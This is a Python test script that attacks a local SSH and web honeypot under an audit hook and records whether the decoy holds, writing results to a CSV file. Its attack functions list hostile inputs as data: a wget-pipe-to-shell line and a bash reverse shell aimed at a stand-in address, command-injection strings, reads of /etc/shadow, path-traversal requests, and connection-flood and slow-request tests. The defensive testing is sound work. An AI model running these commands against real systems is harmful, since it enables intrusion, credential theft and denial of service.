"""Attack the honeypot on this computer and check that it holds. No other machine is contacted.

Usage: python run.py

The decoy runs in its own process, which reports every program it starts, connection it makes and file it
writes. Each attack passes only if the decoy is still answering afterwards and did none of those things.
Also writes the pretend machine's answers for the page in docs/honeypot/.
"""

import asyncio
import csv
import json
import random
import subprocess
import sys
import tempfile
import time
from contextlib import suppress
from pathlib import Path

import asyncssh

from attacks import read, report
from decoy_shell import FETCH, FILES, FIXED, FOLDERS, HOST, PROGRAMS, QUIET, UNAME
from honeypot import LET_IN_AFTER, MAX_COMMANDS

HERE = Path(__file__).parent
MACHINE = HERE.parents[1] / "docs" / "honeypot" / "machine.json"
SSH, WEB = 42222, 48080
DAILY = 3_000_000  # bytes of log allowed, small enough to fill in the test
MOST_MEMORY = 100  # megabytes
EACH = 10  # connections allowed at once from one address
# Runs the decoy and writes down anything it does to the machine it is on.
WATCHED = """
import asyncio, os, sys
from pathlib import Path
import honeypot
logs, seen = Path(sys.argv[1]), open(sys.argv[2], "a", buffering=1)
def watch(name, args):
    if name in ("subprocess.Popen", "os.system", "os.exec", "os.posix_spawn", "os.fork", "socket.connect", "os.remove", "os.rename", "os.mkdir", "os.chmod"):
        seen.write(name + "\\n")
    if name == "open" and isinstance(args[0], (str, Path)) and args[1] and set(args[1]) & set("wax+") and Path(args[0]).parent != logs:
        seen.write(f"write {args[0]}\\n")
async def main():
    honeypot.load_key(logs), honeypot.host_key(logs)
    ssh, pages = await honeypot.start(logs, ssh_port=int(sys.argv[3]), web_port=int(sys.argv[4]), daily_bytes=int(sys.argv[5]), seconds=20)
    sys.addaudithook(watch)
    print("ready", flush=True)
    await ssh.wait_closed()
asyncio.run(main())
"""


def knock(password="123456", **more):
    return asyncssh.connect("127.0.0.1", SSH, username="root", password=password, known_hosts=None, client_keys=None, config=None, **more)


async def get_in():
    for _ in range(LET_IN_AFTER):
        with suppress(asyncssh.PermissionDenied):
            return await knock()


async def ask(raw: bytes, wait: float = 20) -> bytes:
    reader, writer = await asyncio.open_connection("127.0.0.1", WEB)
    try:
        writer.write(raw)
        await writer.drain()
        return await asyncio.wait_for(reader.read(), wait)
    finally:
        writer.close()


async def run_a_program():
    async with await get_in() as conn:
        for line in ("wget http://192.0.2.1/x -O- | sh", "$(touch /tmp/owned)", "python3 -c 'import os; os.system(\"id\")'",
                     "; exec /bin/sh", "`curl 192.0.2.1`", "'; import os; os.system('id') #", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"):
            await conn.run(line)


async def read_real_files():
    async with await get_in() as conn:
        for name in ("/etc/shadow", "../../../../../etc/shadow", "/logs/address.key", "/proc/self/environ", "honeypot.py"):
            answer = (await conn.run(f"cat {name}")).stdout
            assert "No such file" in answer, answer
    for path in ("/../../../../etc/passwd", "/%2e%2e/%2e%2e/etc/passwd", "/..\\..\\etc/passwd", "//etc/passwd"):
        assert b"root:" not in await ask(f"GET {path} HTTP/1.1\r\n\r\n".encode())


async def relay():
    async with await get_in() as conn:
        for attempt in (conn.open_connection("192.0.2.1", 25), conn.open_connection("127.0.0.1", WEB), conn.forward_remote_port("", 0, "192.0.2.1", 80),
                        conn.open_unix_connection("/var/run/docker.sock"), conn.forward_remote_path("/tmp/x", "/tmp/y")):
            try:
                await attempt
            except (asyncssh.ChannelOpenError, asyncssh.ChannelListenError):
                continue
            raise AssertionError("it passed traffic on")


async def upload():
    async with await get_in() as conn:
        with suppress(asyncssh.Error):
            await conn.start_sftp_client()
            raise AssertionError("it accepted files")
        await conn.run("scp -t /tmp", input="C0755 4 x\nboom\0")


async def forge():
    for trick in ('"}\n{"event":"login","source":"forged"}', "\r\n\x1b[2J\x00", "\u2028\u2029\udcff".encode("utf-8", "replace").decode()):
        with suppress(asyncssh.PermissionDenied):
            (await knock(trick)).close()
        await ask(f"GET /{trick} HTTP/1.1\r\nUser-Agent: {trick}\r\n\r\n".encode())


async def crowd():
    links = await asyncio.gather(*(asyncio.open_connection("127.0.0.1", port) for port in (SSH, WEB) for _ in range(500)), return_exceptions=True)
    await asyncio.sleep(1)
    for link in links:
        if not isinstance(link, BaseException):
            link[1].close()


async def stall():
    """Send one byte at a time and never finish."""
    async def slow():
        _, writer = await asyncio.open_connection("127.0.0.1", WEB)
        began = time.monotonic()
        with suppress(OSError):
            while time.monotonic() - began < 40:
                writer.write(b"x")
                await writer.drain()
                await asyncio.sleep(0.5)
        writer.close()
        return time.monotonic() - began
    assert max(await asyncio.gather(*(slow() for _ in range(8)))) < 20, "it waited too long"


async def overstay():
    conn = await get_in()
    began = time.monotonic()
    await asyncio.wait_for(conn.wait_closed(), 30)
    assert time.monotonic() - began < 22


async def giants():
    async with await get_in() as conn:
        with suppress(asyncssh.Error):
            await conn.run("A" * 30_000)
        with suppress(asyncssh.Error, OSError):
            await conn.run("echo " + "$(" * 10_000)
        with suppress(asyncssh.Error, OSError):  # no line break, so it can't be read as a line
            await asyncio.wait_for(conn.run(input="B" * 20_000_000), 15)
    with suppress(OSError):
        await ask(b"POST /login HTTP/1.1\r\nContent-Length: 999999\r\n\r\n" + b"C" * 5_000_000)


async def noise():
    rng = random.Random(0)
    for _ in range(100):
        for port in (SSH, WEB):
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            writer.write((b"SSH-2.0-x\r\n" if rng.random() < 0.5 else b"") + rng.randbytes(rng.randint(1, 3000)) + b"\r\n\r\n")
            with suppress(OSError, TimeoutError):
                await asyncio.wait_for(reader.read(), 2)
            writer.close()


async def fill_the_log():
    async with await get_in() as conn:
        await conn.run(input=("echo " + "D" * 900 + "\n") * (MAX_COMMANDS + 50))
    for start in range(0, 3000, 8):
        await asyncio.gather(*(ask(f"GET /{i} HTTP/1.1\r\nUser-Agent: {'E' * 1900}\r\n\r\n".encode()) for i in range(start, start + 8)))


ATTACKS = [
    ("Run a program on it", run_a_program), ("Read its real files", read_real_files), ("Attack other machines through it", relay),
    ("Upload a file", upload), ("Fake a log entry", forge), ("Send 200 bursts of random bytes", noise), ("Send huge commands and requests", giants),
    ("Open 1,000 connections at once", crowd), ("Keep a request open by sending it slowly", stall), ("Stay logged in for ever", overstay),
    ("Fill its disk with log entries", fill_the_log),
]


async def answering() -> bool:
    page = await ask(b"GET / HTTP/1.1\r\n\r\n", 5)
    async with await get_in() as conn:
        return b"Device login" in page and (await conn.run("whoami")).stdout == "root\n"


def memory(pid: int) -> int:
    """The most memory it has used, in megabytes."""
    status = Path(f"/proc/{pid}/status").read_text()
    return int(status.partition("VmHWM:")[2].split()[0]) // 1024


def damage(logs: Path, pid: int, before: int) -> str:
    """What an attack did to the log or the memory, if anything. Answering visitors isn't proof of health."""
    text = "".join(path.read_text(encoding="utf-8") for path in logs.glob("*.jsonl"))
    if len(text) > DAILY + 200:
        return f"the log grew to {len(text)} bytes"
    try:
        events = [json.loads(line) for line in text.split("\n")[:-1]]
    except ValueError:
        return "the log is no longer readable"
    if len({e["source"] for e in events if "source" in e}) > 1:
        return "the log has an entry from someone who was never there"
    inside = most = 0
    for event in events[before:]:
        inside += (event["event"] == "connect") - (event["event"] == "end")
        most = max(most, inside)
    if most > EACH:
        return f"one address had {most} connections at once"
    return f"it used {memory(pid)} MB of memory" if memory(pid) > MOST_MEMORY else ""


async def attack(folder: Path) -> list[dict]:
    logs, seen = folder / "logs", folder / "seen.txt"
    decoy = subprocess.Popen([sys.executable, "-c", WATCHED, logs, seen, str(SSH), str(WEB), str(DAILY)], cwd=HERE, stdout=subprocess.PIPE, text=True)
    rows = []
    try:
        assert decoy.stdout.readline() == "ready\n"
        for name, method in ATTACKS:
            done, problem, began = seen.read_text(), "", time.monotonic()
            before = sum(len(path.read_text(encoding="utf-8").splitlines()) for path in logs.glob("*.jsonl"))
            try:
                await method()
            except (AssertionError, asyncssh.Error, OSError, TimeoutError) as error:
                problem = f"{type(error).__name__}: {error}"
            await asyncio.sleep(0.5)
            try:
                alive = await answering()
            except (asyncssh.Error, OSError, TimeoutError) as error:
                alive, problem = False, problem or f"afterwards, {type(error).__name__}: {error}"
            problem = problem or damage(logs, decoy.pid, before)
            acted = seen.read_text()[len(done):].split("\n")[0]
            rows.append({"Attack": name, "Held": not problem and alive and not acted, "Seconds": round(time.monotonic() - began, 1),
                         "MemoryMB": memory(decoy.pid), "LogKB": sum(f.stat().st_size for f in logs.glob("*.jsonl")) // 1000, "Problem": problem or acted})
            print(rows[-1])
    finally:
        decoy.kill()
    print("\n" + report(read(logs)))
    return rows


def save_machine() -> None:
    """The page's copy of the pretend machine comes from here, so the two can't drift apart."""
    machine = {"host": HOST, "files": FILES, "folders": FOLDERS, "uname": UNAME, "fixed": FIXED, "quiet": sorted(QUIET), "fetch": sorted(FETCH),
               "programs": sorted(PROGRAMS)}
    MACHINE.write_text(json.dumps(machine, indent=1) + "\n", encoding="utf-8")


def main() -> None:
    save_machine()
    with tempfile.TemporaryDirectory() as folder:
        rows = asyncio.run(attack(Path(folder)))
    (HERE / "results").mkdir(exist_ok=True)
    with (HERE / "results" / "attacks.csv").open("w", newline="", encoding="utf-8") as file:
        table = csv.DictWriter(file, rows[0])
        table.writeheader()
        table.writerows(rows)
    print(f"\n{sum(r['Held'] for r in rows)} of {len(rows)} attacks held off")


if __name__ == "__main__":
    main()
